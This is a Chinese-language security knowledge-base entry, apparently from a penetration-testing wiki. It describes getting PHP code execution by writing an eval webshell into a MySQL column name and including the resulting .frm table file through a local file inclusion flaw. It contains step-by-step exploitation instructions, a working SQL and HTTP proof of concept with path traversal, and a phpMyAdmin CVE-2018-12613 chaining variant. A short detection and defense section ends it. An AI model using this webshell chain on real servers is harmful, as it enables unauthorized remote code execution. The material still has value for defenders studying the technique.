---
id: web-php-file-inclusion-mysql-frm-datafile-include-payload
title: MySQL .frm 表结构文件作为 LFI 载荷载体：把一句话写进列名，include datadir/db/table.frm 执行 PHP
type: scenario
domain: web
path: web/php/file-inclusion
technique: mysql-frm-datafile-lfi-payload-carrier
aliases:
- .frm 文件包含
- MySQL 数据文件包含
- frm 写马
- 列名写一句话
- datadir 包含 getshell
tags:
- php
- file-inclusion
- lfi
- mysql
- frm
- webshell
- payload-carrier
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V764
  verified_at: '2026-11-14T15:42:23+08:00'
  notes: 已对照原文与29张截图核对：demo.shell 表以列名承载一句话、SHOW VARIABLES LIKE '%datadir%' 得 D:\phpstudy_pro\Extensions\MySQL5.7.26\data、shell.frm 中可见明文 <?php @eval($_GET['s']);?>、四级 ../ 包含后 phpinfo 执行，均与原文一致；.frm/MyISAM/MySQL 8.0 边界与 datadir 可读前提描述准确，原文未显式标记受影响版本故未设置。dedup 候选均为不同载体或不同机制（new/related），dup-scan 无本篇pair。未复跑PoC、未对真实目标验证。
---

## 一句话结论

存在任意文件包含且攻击者能执行 SQL 时，可以把 PHP 代码写进表名/列名等标识符，MySQL 会把标识符原文保存在数据目录的 `.frm` 表结构文件里（文件无 PHP 后缀、Web 服务器不会直接解析它），再让 `include` 包含该 `.frm`，PHP 解析到其中的 `<?php` 标签即执行代码；该路径不依赖 Web 目录写权限，也绕开 `secure_file_priv` 对 `INTO OUTFILE` 的限制。

## 原理

- MySQL 5.7 及更早版本（MyISAM/InnoDB）用 `.frm` 保存每张表的表结构元数据，表名、列名、注释等标识符以明文串形式存在于这份二进制文件中。
- MySQL 标识符放在反引号内时可以包含空格、`<>?$()` 等特殊字符，因此 `<?php ... ?>` 可以作为合法列名建表并成功落盘。
- Web 服务器不会把 `.frm` 当 PHP 解析，但 PHP 的 `include`/`require` 不关心扩展名：只要进程读得到文件字节流，解析器就会扫描 `<?php ... ?>` 并执行，文件头部的二进制内容只是被当作普通输出（可能回显乱码）。
- 相比写马类手法：不需要 `FILE` 权限、不需要 Web 目录可写、不依赖日志或临时文件，只需要 DDL 权限（如 CREATE TABLE）和已知的 datadir；代价是链上必须先存在一个文件包含点。
- 前提边界：Web 进程必须能读 datadir（Windows phpstudy、同用户部署、容器内同用户等场景常见；Linux 发行版默认 `/var/lib/mysql` 权限 700 归 mysql 用户，通常读不到）。MySQL 8.0 起 InnoDB 元数据迁入数据字典，不再生成 `.frm`，需按目标版本核实。

## 触发条件

- 存在可包含本地文件的 include/require 点（如 phpMyAdmin CVE-2018-12613，或任意 LFI）。
- 攻击者能执行 SQL（数据库管理后台的 SQL 窗口、SQL 注入的堆叠语句、已知数据库凭据等），且具备建表权限。
- 知道或能查询 `datadir`（`SELECT @@datadir` / `SHOW VARIABLES LIKE '%datadir%'`）。
- Web 进程对 `<datadir>/<db>/<table>.frm` 可读。

## 利用步骤

1. 确认文件包含点与 SQL 执行能力。
2. 查询数据目录：`SELECT @@datadir;`。
3. 建表并把一句话写成列名（或表名、表注释）：
   `CREATE TABLE demo.shell (`<?php @eval($_GET['s']);?>` INT NOT NULL) ENGINE=MyISAM;`
4. 包含该表的结构文件 `<datadir>/demo/shell.frm`；若包含点只接受相对路径，从 Web 目录用 `../` 逐级回溯到 datadir（原文在 phpMyAdmin 目录下用四级 `../../../../Extensions/MySQL5.7.26/data/demo/shell.frm`）。
5. 请求时附带 `s=phpinfo();` 验证执行，再换成命令执行函数。
6. 测试结束后 `DROP TABLE demo.shell` 清理（删除表后 `.frm` 文件才消失）。

## PoC

```sql
SELECT @@datadir;
CREATE TABLE demo.shell (`<?php @eval($_GET['s']);?>` INT NOT NULL) ENGINE=MyISAM;
```

```http
GET /vuln/include.php?file=../../../../<datadir>/demo/shell.frm&s=phpinfo(); HTTP/1.1
Host: target
```

配合 phpMyAdmin CVE-2018-12613 时，包含参数形如 `target=db_sql.php%253f/../../../../<datadir>/demo/shell.frm`。

## 变体与关联

- 与 phpMyAdmin CVE-2018-12613 组合的完整链见 [[web-php-file-inclusion-phpmyadmin-cve-2018-12613-target-lfi-rce]]。
- 同类「把代码藏进数据文件再包含」的载体还有 Session 文件（[[web-php-file-inclusion-session-poisoning-sess-file]]）、访问/错误日志（[[web-php-file-inclusion-access-log-poisoning-webshell]]、[[web-php-file-inclusion-php-error-log-poisoning-webshell]]）、上传图片（[[web-php-file-inclusion-upload-jpg-script-tag-lfi]]）。
- 若 datadir 不可读但 Web 目录可写，改用 `INTO OUTFILE` 或日志写马，见 [[pentest-initial-access-mysql-outfile-webshell-apache-config-webroot]]、[[web-generic-sqli-mysql-slow-query-log-webshell]]。
- 变体：payload 放进表名或表注释同样会写入 `.frm`；目标为 MySQL 8.0+ 时该载体失效，需要换成数据字典相关文件或其他载体。

## 检测与防御

- 检测：DDL 审计中出现含 `<?php`、`eval`、`system` 等特征的表名/列名；`CREATE TABLE` 后 Web 进程读取 datadir；include 报错路径指向 `.frm` 文件。
- 防御：数据库账号最小权限（业务/建站账号不给 CREATE 等 DDL 权限）；数据目录权限收紧到仅数据库用户可读；修复文件包含点并限定 `include` 使用固定文件映射；`open_basedir` 排除 datadir。
